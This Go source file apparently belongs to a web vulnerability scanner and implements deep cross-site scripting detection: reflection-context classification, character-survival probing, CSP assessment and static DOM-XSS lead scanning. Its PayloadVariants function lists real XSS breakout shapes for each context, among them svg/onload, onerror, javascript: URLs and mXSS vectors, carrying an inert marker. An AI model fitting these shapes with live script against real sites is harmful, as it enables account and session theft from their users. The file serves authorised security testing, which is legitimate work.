package detect

import (
	"regexp"
	"strings"
)

// xssdeep_lane.go — deep XSS layer beyond single-reflection,
// single-payload probing (lane: xss-deep, 2026-12-25).
//
// Gaps this closes over xssctx.go:
//  1. probeXSS classified only the FIRST reflection. A value
//     reflected in <title> AND in body text was judged by the
//     title occurrence alone. ReflectionOccurrences returns
//     every occurrence with its own sink.
//  2. Sink kinds were coarse: quoted vs unquoted attribute,
//     event-handler attribute, RCDATA (title/textarea),
//     foreign content (svg/math — the mXSS mutation surface),
//     JS template literal and srcdoc all collapsed into
//     attribute/unknown. ClassifySinkDeep separates them.
//  3. One payload per sink: when a WAF/filter strips '<' the
//     html-text payload dies silently. CharSurvival measures
//     which metacharacters survive reflection verbatim, and
//     PayloadVariants only offers shapes whose required chars
//     survived — tailored, not sprayed.
//  4. "Rendered" ignored CSP: an inline-handler payload under
//     script-src 'self' (no unsafe-inline/nonce) does not
//     execute. AssessCSP names that so executable-context is
//     not claimed where the browser would block it.
//  5. DOM side had source->sink pairs only. ScanDOMRisks adds
//     the static leads a human checks next: postMessage with
//     no origin check, DOM-clobbering ids, mXSS-risk shapes,
//     jQuery .html() sinks, location assignment sinks.
//
// Everything here is inert-marker analysis: no alert(), no
// executable call is composed; the marker token is the payload
// value exactly as in xssctx.go / magic_xss.go. Static DOM
// risks are LEADS (needs-review), never findings — confirmation
// still needs the two-signal rule in confirm.go/registry.go.

// DeepSinkKind refines SinkKind for the contexts the coarse
// classifier collapsed.
type DeepSinkKind string

const (
	DeepHTMLText       DeepSinkKind = "html-text"
	DeepAttrDouble     DeepSinkKind = "attr-double-quoted"
	DeepAttrSingle     DeepSinkKind = "attr-single-quoted"
	DeepAttrUnquoted   DeepSinkKind = "attr-unquoted"
	DeepEventHandler   DeepSinkKind = "event-handler-attr"
	DeepURLAttr        DeepSinkKind = "url-attr"
	DeepSrcdoc         DeepSinkKind = "srcdoc-attr"
	DeepJSString       DeepSinkKind = "js-string"
	DeepJSTemplate     DeepSinkKind = "js-template-literal"
	DeepJSSink         DeepSinkKind = "js-sink"
	DeepRCDATA         DeepSinkKind = "rcdata"          // title/textarea: breakout needs the close tag
	DeepForeignContent DeepSinkKind = "foreign-content" // svg/math: mXSS mutation surface
	DeepComment        DeepSinkKind = "comment"
	DeepStyle          DeepSinkKind = "style"
	DeepUnknown        DeepSinkKind = "unknown"
)

// Occurrence is one reflection of the marker in a body.
type Occurrence struct {
	Offset int
	Sink   DeepSinkKind
	Tag    string // enclosing tag name when inside one, else ""
	Attr   string // attribute name when inside an attribute value, else ""
}

// ReflectionOccurrences returns every occurrence of marker in
// body with its deep sink classification, in body order.
func ReflectionOccurrences(body, marker string) []Occurrence {
	if marker == "" {
		return nil
	}
	var out []Occurrence
	from := 0
	for {
		rel := strings.Index(body[from:], marker)
		if rel < 0 {
			return out
		}
		off := from + rel
		sink, tag, attr := ClassifySinkDeep(body, off)
		out = append(out, Occurrence{Offset: off, Sink: sink, Tag: tag, Attr: attr})
		from = off + len(marker)
	}
}

// BestOccurrence picks the most exploitable occurrence: a live
// executable context beats RCDATA/foreign-content, which beat
// comment/style/unknown. Returns false when there are none.
func BestOccurrence(occs []Occurrence) (Occurrence, bool) {
	rank := func(k DeepSinkKind) int {
		switch k {
		case DeepHTMLText, DeepEventHandler, DeepJSSink, DeepSrcdoc:
			return 5
		case DeepAttrDouble, DeepAttrSingle, DeepAttrUnquoted, DeepJSString, DeepJSTemplate, DeepURLAttr:
			return 4
		case DeepRCDATA, DeepForeignContent:
			return 3
		case DeepComment, DeepStyle:
			return 1
		}
		return 0
	}
	best, bestRank, found := Occurrence{}, -1, false
	for _, o := range occs {
		if r := rank(o.Sink); r > bestRank {
			best, bestRank, found = o, r, true
		}
	}
	return best, found
}

var (
	attrRe  = regexp.MustCompile(`([a-zA-Z-]+)\s*=\s*(["']?)[^"'>]*$`)
	tagRe   = regexp.MustCompile(`^<\s*([a-zA-Z][a-zA-Z0-9-]*)`)
	eventRe = regexp.MustCompile(`^on[a-z]+$`)
)

// ClassifySinkDeep classifies the reflection at offset with
// quote/attribute/foreign-content granularity. It also returns
// the enclosing tag and attribute names when inside a tag.
func ClassifySinkDeep(body string, offset int) (DeepSinkKind, string, string) {
	if offset < 0 || offset > len(body) {
		return DeepUnknown, "", ""
	}
	before := body[:offset]
	lower := strings.ToLower(before)

	if strings.LastIndex(before, "<!--") > strings.LastIndex(before, "-->") {
		return DeepComment, "", ""
	}
	// Foreign content first: inside <svg>/<math> the HTML parser
	// mutates the tree on re-serialization (mXSS surface), and a
	// <script> inside svg is not the same context as HTML script.
	for _, tag := range []string{"svg", "math"} {
		if strings.LastIndex(lower, "<"+tag) > strings.LastIndex(lower, "</"+tag) {
			// Still inside a tag within the foreign element?
			if lt := strings.LastIndex(before, "<"); lt > strings.LastIndex(before, ">") {
				t, a, q := tagAttrQuote(lower[lt:])
				return attrSink(a, q), t, a
			}
			return DeepForeignContent, tag, ""
		}
	}
	if strings.LastIndex(lower, "<script") > strings.LastIndex(lower, "</script") {
		tail := lower
		if len(tail) > 400 {
			tail = tail[len(tail)-400:]
		}
		for _, call := range jsSinkCalls {
			if strings.Contains(tail, call) {
				return DeepJSSink, "script", ""
			}
		}
		// Template literal: an odd number of backticks since the
		// script open (approximation, named as such).
		scriptStart := strings.LastIndex(lower, "<script")
		if strings.Count(before[scriptStart:], "`")%2 == 1 {
			return DeepJSTemplate, "script", ""
		}
		return DeepJSString, "script", ""
	}
	for _, tag := range []string{"title", "textarea"} {
		if strings.LastIndex(lower, "<"+tag) > strings.LastIndex(lower, "</"+tag) {
			return DeepRCDATA, tag, ""
		}
	}
	if strings.LastIndex(lower, "<style") > strings.LastIndex(lower, "</style") {
		return DeepStyle, "style", ""
	}
	if lt := strings.LastIndex(before, "<"); lt > strings.LastIndex(before, ">") {
		t, a, q := tagAttrQuote(lower[lt:])
		return attrSink(a, q), t, a
	}
	return DeepHTMLText, "", ""
}

func tagAttrQuote(tagText string) (tag, attr, quote string) {
	if m := tagRe.FindStringSubmatch(tagText); m != nil {
		tag = m[1]
	}
	if m := attrRe.FindStringSubmatch(tagText); m != nil {
		attr, quote = m[1], m[2]
	}
	return tag, attr, quote
}

func attrSink(attr, quote string) DeepSinkKind {
	switch {
	case attr == "srcdoc":
		return DeepSrcdoc
	case eventRe.MatchString(attr):
		return DeepEventHandler
	case attr == "href" || attr == "src" || attr == "action" || attr == "formaction" || attr == "xlink:href":
		return DeepURLAttr
	case quote == `"`:
		return DeepAttrDouble
	case quote == "'":
		return DeepAttrSingle
	default:
		return DeepAttrUnquoted
	}
}

// CharProbeChars are the metacharacters whose survival decides
// which payload shapes are even possible.
const CharProbeChars = "<>\"'`/()=;{}[]"

// CharProbe is the benign survival probe: marker, the chars,
// marker again. Send it as the parameter value; feed the
// response body to AnalyzeCharSurvival.
func CharProbe(marker string) string {
	return marker + CharProbeChars + marker
}

// CharSurvival reports, per probe char, whether it reflected
// verbatim between the two markers. Entity-encoded (&lt;),
// stripped, or backslash-escaped chars count as NOT surviving:
// the payload shapes needing them would not parse as code.
func AnalyzeCharSurvival(body, marker string) map[byte]bool {
	out := map[byte]bool{}
	for i := 0; i < len(CharProbeChars); i++ {
		out[CharProbeChars[i]] = false
	}
	first := strings.Index(body, marker)
	if first < 0 {
		return out
	}
	rest := body[first+len(marker):]
	second := strings.Index(rest, marker)
	if second < 0 {
		return out
	}
	between := rest[:second]
	for i := 0; i < len(CharProbeChars); i++ {
		c := CharProbeChars[i]
		// Verbatim and not backslash-escaped.
		for j := 0; j < len(between); j++ {
			if between[j] == c && (j == 0 || between[j-1] != '\\') {
				out[c] = true
				break
			}
		}
	}
	return out
}

// PayloadVariants returns ordered inert-marker payload shapes
// for a deep sink, filtered to shapes whose required chars all
// survived (profile nil = no filtering measured, all shapes).
// Order is most-direct first. Unknown/comment/style get none:
// firing generic payloads at unplaced reflections is what this
// engine does not do.
func PayloadVariants(kind DeepSinkKind, marker string, profile map[byte]bool) []string {
	var shapes []string
	switch kind {
	case DeepHTMLText:
		shapes = []string{
			"<svg/onload=" + marker + ">",
			"<img src=x onerror=" + marker + ">",
			"<details open ontoggle=" + marker + ">",
			"<math><annotation-xml encoding=text/html><svg onload=" + marker + ">",
		}
	case DeepAttrDouble:
		shapes = []string{
			"\" onmouseover=" + marker,
			"\"><svg/onload=" + marker + ">",
			"\" autofocus onfocus=" + marker,
		}
	case DeepAttrSingle:
		shapes = []string{
			"' onmouseover=" + marker,
			"'><svg/onload=" + marker + ">",
			"' autofocus onfocus=" + marker,
		}
	case DeepAttrUnquoted:
		shapes = []string{
			" onmouseover=" + marker,
			"><svg/onload=" + marker + ">",
		}
	case DeepEventHandler:
		// Already inside a handler: the marker position is code.
		shapes = []string{marker, ";" + marker + ";//"}
	case DeepURLAttr:
		shapes = []string{
			"javascript:" + marker,
			"JaVaScRiPt:" + marker,
			" javascript:" + marker,
			"data:text/html,<svg/onload=" + marker + ">",
		}
	case DeepSrcdoc:
		shapes = []string{"<svg/onload=" + marker + ">"}
	case DeepJSString:
		shapes = []string{
			"';" + marker + ";//",
			"\";" + marker + ";//",
			"</script><svg/onload=" + marker + ">",
		}
	case DeepJSTemplate:
		shapes = []string{
			"${" + marker + "}",
			"`;" + marker + ";//",
			"</script><svg/onload=" + marker + ">",
		}
	case DeepJSSink:
		shapes = []string{marker}
	case DeepRCDATA:
		// Breakout needs the matching close tag; caller knows
		// title vs textarea from Occurrence.Tag — offer both,
		// the wrong one simply reflects inert.
		shapes = []string{
			"</title><svg/onload=" + marker + ">",
			"</textarea><svg/onload=" + marker + ">",
		}
	case DeepForeignContent:
		shapes = []string{
			"<svg/onload=" + marker + ">",
			"<math><annotation-xml encoding=text/html><svg onload=" + marker + ">",
			"<svg><animate onbegin=" + marker + " attributeName=x dur=1s>",
		}
	default:
		return nil
	}
	if profile == nil {
		return shapes
	}
	var kept []string
	for _, s := range shapes {
		ok := true
		for i := 0; i < len(CharProbeChars); i++ {
			c := CharProbeChars[i]
			if strings.IndexByte(s, c) >= 0 && !profile[c] {
				ok = false
				break
			}
		}
		if ok {
			kept = append(kept, s)
		}
	}
	return kept
}

// CSPAssessment is the executable-context reading of a
// Content-Security-Policy header value.
type CSPAssessment struct {
	Present           bool
	UnsafeInline      bool // script-src/default-src allows 'unsafe-inline'
	NonceOrHash       bool // script-src carries nonce/hash (inline handler attrs still blocked)
	StrictDynamic     bool
	ObjectSrcNone     bool
	BaseURISet        bool
	InlineAttrBlocked bool // inline event-handler attributes would not execute
	Note              string
}

// AssessCSP parses a CSP header value (not report-only).
// Inline event-handler attributes execute only with
// 'unsafe-inline' in the effective script directive and no
// nonce/hash/'strict-dynamic' (which make browsers ignore
// unsafe-inline). Absent CSP = inline executes.
func AssessCSP(header string) CSPAssessment {
	a := CSPAssessment{}
	header = strings.TrimSpace(header)
	if header == "" {
		a.Note = "no CSP: inline handler executes if rendered"
		return a
	}
	a.Present = true
	directives := map[string][]string{}
	for _, part := range strings.Split(header, ";") {
		fields := strings.Fields(strings.TrimSpace(part))
		if len(fields) == 0 {
			continue
		}
		directives[strings.ToLower(fields[0])] = fields[1:]
	}
	script := directives["script-src"]
	if script == nil {
		script = directives["default-src"]
	}
	for _, tok := range script {
		lt := strings.ToLower(tok)
		switch {
		case lt == "'unsafe-inline'":
			a.UnsafeInline = true
		case strings.HasPrefix(lt, "'nonce-") || strings.HasPrefix(lt, "'sha256-") || strings.HasPrefix(lt, "'sha384-") || strings.HasPrefix(lt, "'sha512-"):
			a.NonceOrHash = true
		case lt == "'strict-dynamic'":
			a.StrictDynamic = true
		}
	}
	if v, ok := directives["object-src"]; ok {
		for _, tok := range v {
			if strings.ToLower(tok) == "'none'" {
				a.ObjectSrcNone = true
			}
		}
	}
	_, a.BaseURISet = directives["base-uri"]
	a.InlineAttrBlocked = !a.UnsafeInline || a.NonceOrHash || a.StrictDynamic
	if a.InlineAttrBlocked {
		a.Note = "CSP blocks inline event-handler execution: rendered payload is not executable-context without a bypass (nonce leak, unsafe-eval chain, JSONP/script gadget) — needs-review, severity reduced"
	} else {
		a.Note = "CSP allows unsafe-inline: rendered inline handler executes"
	}
	return a
}

// DOMRisk is one static DOM-XSS lead. Leads are needs-review
// only; confirmation needs a live source->sink taint trace.
type DOMRisk struct {
	Kind   string
	Detail string
}

var (
	postMessageRe  = regexp.MustCompile(`addEventListener\s*\(\s*['"]message['"]`)
	originCheckRe  = regexp.MustCompile(`\.origin\s*(===|!==|==|!=)|\.origin\.endsWith|\.origin\.includes|allowedOrigins|trustedOrigins`)
	jquerySinkRe   = regexp.MustCompile(`\$\([^)]*\)\s*\.\s*(html|append|prepend|before|after|replaceWith)\s*\(`)
	locationSinkRe = regexp.MustCompile(`(location\s*(\.href|\.assign|\.replace)?\s*=|location\.(assign|replace)\s*\()`)
	clobberRe      = regexp.MustCompile(`(?i)\b(id|name)\s*=\s*["']([a-zA-Z_$][a-zA-Z0-9_$]*)["']`)
	innerHTMLRe    = regexp.MustCompile(`\.(innerHTML|outerHTML)\s*\+?=|insertAdjacentHTML\s*\(|document\.write(ln)?\s*\(`)
	domPurifyRe    = regexp.MustCompile(`(?i)DOMPurify\.sanitize`)
	ttRe           = regexp.MustCompile(`trustedTypes\.createPolicy|require-trusted-types-for`)
)

// clobberNames are window/document properties an id/name
// attribute can shadow (DOM clobbering surface).
var clobberNames = map[string]bool{
	"location": true, "document": true, "window": true, "self": true,
	"top": true, "parent": true, "frames": true, "opener": true,
	"history": true, "navigator": true, "localStorage": true,
	"sessionStorage": true, "cookie": true, "domain": true,
	"referrer": true, "forms": true, "images": true, "links": true,
	"scripts": true, "anchors": true, "embeds": true, "plugins": true,
	"config": true, "settings": true, "options": true, "data": true,
	"user": true, "admin": true, "token": true, "auth": true,
	"api": true, "url": true, "href": true, "src": true, "action": true,
	"defaultView": true, "body": true, "head": true, "title": true,
}

// ScanDOMRisks statically scans an HTML/JS document for DOM-XSS
// leads beyond recorded source->sink pairs. Each kind is
// reported at most once per document (distinct leads, not
// event totals).
func ScanDOMRisks(doc string) []DOMRisk {
	var risks []DOMRisk
	seen := map[string]bool{}
	add := func(kind, detail string) {
		if !seen[kind] {
			seen[kind] = true
			risks = append(risks, DOMRisk{Kind: kind, Detail: detail})
		}
	}
	if postMessageRe.MatchString(doc) && !originCheckRe.MatchString(doc) {
		add("postmessage-no-origin", "message listener with no origin check in document: any origin can feed the handler; trace event.data to a sink live before claiming")
	}
	if jquerySinkRe.MatchString(doc) {
		add("jquery-html-sink", "jQuery .html()/append-family sink present: taint-check its argument source live")
	}
	if locationSinkRe.MatchString(doc) {
		add("location-sink", "location assignment sink present: javascript:/open-redirect taint check needed (source must be attacker-controlled)")
	}
	for _, m := range clobberRe.FindAllStringSubmatch(doc, -1) {
		if clobberNames[m[2]] {
			add("dom-clobbering", "id/name=\""+m[2]+"\" shadows a window/document property: clobbering lead, confirm a script reads the clobbered property")
			break
		}
	}
	lower := strings.ToLower(doc)
	if innerHTMLRe.MatchString(doc) &&
		(strings.Contains(lower, "<noscript") || strings.Contains(lower, "<title") ||
			strings.Contains(lower, "<textarea") || strings.Contains(lower, "<svg") ||
			strings.Contains(lower, "<math") || strings.Contains(lower, "<template")) {
		add("mxss-risk", "innerHTML-family sink in a document with RCDATA/foreign-content/template elements: mutation-XSS surface, confirm by re-serialization in a real browser")
	}
	if domPurifyRe.MatchString(doc) && innerHTMLRe.MatchString(doc) {
		add("sanitizer-present", "DOMPurify sanitize + innerHTML: check version/config (RETURN_TRUSTED_TYPE, allowed tags) — presence is a lead, not a bypass claim")
	}
	if innerHTMLRe.MatchString(doc) && !ttRe.MatchString(doc) {
		add("no-trusted-types", "innerHTML-family sinks with no Trusted Types policy in document: DOM sink enforcement absent")
	}
	return risks
}

// DeepXSSPlan is the one-call integration surface for probeXSS:
// given the marker-reflection body and the response CSP header,
// it returns every occurrence, the best sink, tailored variant
// shapes for that sink (unfiltered until a CharProbe round-trip
// supplies a profile), and whether an inline-handler landing
// may be claimed executable-context under that CSP.
type DeepXSSPlan struct {
	Occurrences     []Occurrence
	Best            Occurrence
	HasBest         bool
	Variants        []string
	CSP             CSPAssessment
	ExecutableClaim bool // false under inline-blocking CSP: needs-review ceiling
	Note            string
}

// PlanDeepXSS builds the plan. profile may be nil (no CharProbe
// sent yet); pass AnalyzeCharSurvival output to filter variants.
func PlanDeepXSS(body, marker, cspHeader string, profile map[byte]bool) DeepXSSPlan {
	occs := ReflectionOccurrences(body, marker)
	plan := DeepXSSPlan{Occurrences: occs, CSP: AssessCSP(cspHeader)}
	best, ok := BestOccurrence(occs)
	plan.Best, plan.HasBest = best, ok
	if !ok {
		plan.Note = "no reflection: nothing to classify"
		return plan
	}
	plan.Variants = PayloadVariants(best.Sink, marker, profile)
	plan.ExecutableClaim = !plan.CSP.InlineAttrBlocked
	if len(plan.Variants) == 0 {
		plan.Note = "reflected in " + string(best.Sink) + " but no variant survives the measured char filter: needs-review, never a finding"
		plan.ExecutableClaim = false
		return plan
	}
	plan.Note = plan.CSP.Note
	return plan
}
